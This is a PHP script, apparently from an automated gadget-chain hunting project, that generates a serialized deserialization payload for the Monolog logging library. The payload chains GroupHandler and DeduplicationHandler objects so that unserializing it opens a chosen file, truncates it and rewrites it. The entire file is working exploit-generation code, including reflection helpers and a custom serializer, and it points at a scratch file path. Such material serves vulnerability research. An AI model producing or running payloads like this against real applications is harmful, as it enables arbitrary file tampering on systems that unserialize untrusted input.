<?php
/**
 * PHP deserialization-chain payload generator
 * project: monolog  chain: fd-3
 * chain: Handler::__destruct` on `GroupHandler → GroupHandler::close` :108 → `Dedup::close` (BufferHandler.php:111) → `Dedup::flush` :58 → `collectLogs` :146 → `fopen(store,'rw+')` :152 → `fgets` :167 → `ftruncate` :173 → rewrite :176 → ftruncate($handle,0)` + rewrite DeduplicationHandler.php:173–176 (arbitr
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-3.php > payload.ser
 */

namespace Monolog\Handler {
#[\AllowDynamicProperties]
class GroupHandler {
    public $handlers;
    public $bubble;
    public $processors;
}

#[\AllowDynamicProperties]
class DeduplicationHandler {
    public $deduplicationStore;
    public $deduplicationLevel;
    public $time;
    public $gc;
    public $handler;
    public $bufferSize;
    public $bufferLimit;
    public $flushOnOverflow;
    public $buffer;
    public $initialized;
    public $level;
    public $bubble;
    public $processors;
}

#[\AllowDynamicProperties]
class NullHandler {
    public $level;
}
}

namespace Monolog {
#[\AllowDynamicProperties]
class LogRecord {
    public $datetime;
    public $channel;
    public $level;
    public $message;
    public $context;
    public $extra;
    public $formatted;
}

enum Level {
    // enum stub (real enum wins once loaded via bootstrap)
    case Debug; case Emergency;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/monolog/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        $n += 3; // DateTime/DateTimeImmutable fragment always has 3 property values (date/timezone_type/timezone)
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if ($cn !== 'DateTimeZone' && method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Monolog\\Handler\\GroupHandler'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00handlers", "\x00*\x00bubble", "\x00*\x00processors"];
$v3 = (new \ReflectionClass('Monolog\\Handler\\DeduplicationHandler'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00*\x00deduplicationStore", "\x00*\x00deduplicationLevel", "\x00*\x00time", "\x00*\x00gc", "\x00*\x00handler", "\x00*\x00bufferSize", "\x00*\x00bufferLimit", "\x00*\x00flushOnOverflow", "\x00*\x00buffer", "\x00*\x00initialized", "\x00*\x00level", "\x00*\x00bubble", "\x00*\x00processors"];
setp($v3, "deduplicationStore", "/data/phpggc-hunt/projects/monolog/exh/scratch/fd-3/dedupstore.log");
setp($v3, "deduplicationLevel", enum_of(\Monolog\Level::Debug));
setp($v3, "time", -10000000000);
setp($v3, "gc", true);
$v8 = (new \ReflectionClass('Monolog\\Handler\\NullHandler'))->newInstanceWithoutConstructor();
$v8->__props = ["\x00Monolog\\Handler\\NullHandler\x00level"];
setp($v8, "level", enum_of(\Monolog\Level::Debug));
setp($v3, "handler", $v8);
setp($v3, "bufferSize", 1);
setp($v3, "bufferLimit", 0);
setp($v3, "flushOnOverflow", false);
$v14 = (new \ReflectionClass('Monolog\\LogRecord'))->newInstanceWithoutConstructor();
$v14->__props = ["datetime", "channel", "level", "message", "context", "extra", "formatted"];
$v15 = new DT("O:17:\"DateTimeImmutable\":3:{s:4:\"date\";s:26:\"2026-01-02 03:04:05.000000\";s:13:\"timezone_type\";i:3;s:8:\"timezone\";s:3:\"UTC\";}");
setp($v14, "datetime", $v15);
setp($v14, "channel", "hunt");
setp($v14, "level", enum_of(\Monolog\Level::Emergency));
setp($v14, "message", "fd3-current-line");
setp($v14, "context", []);
setp($v14, "extra", []);
setp($v14, "formatted", null);
setp($v3, "buffer", [0 => $v14]);
setp($v3, "initialized", true);
setp($v3, "level", enum_of(\Monolog\Level::Debug));
setp($v3, "bubble", true);
setp($v3, "processors", []);
setp($v1, "handlers", [0 => $v3]);
setp($v1, "bubble", true);
setp($v1, "processors", []);

echo hunt_ws($v1);
}
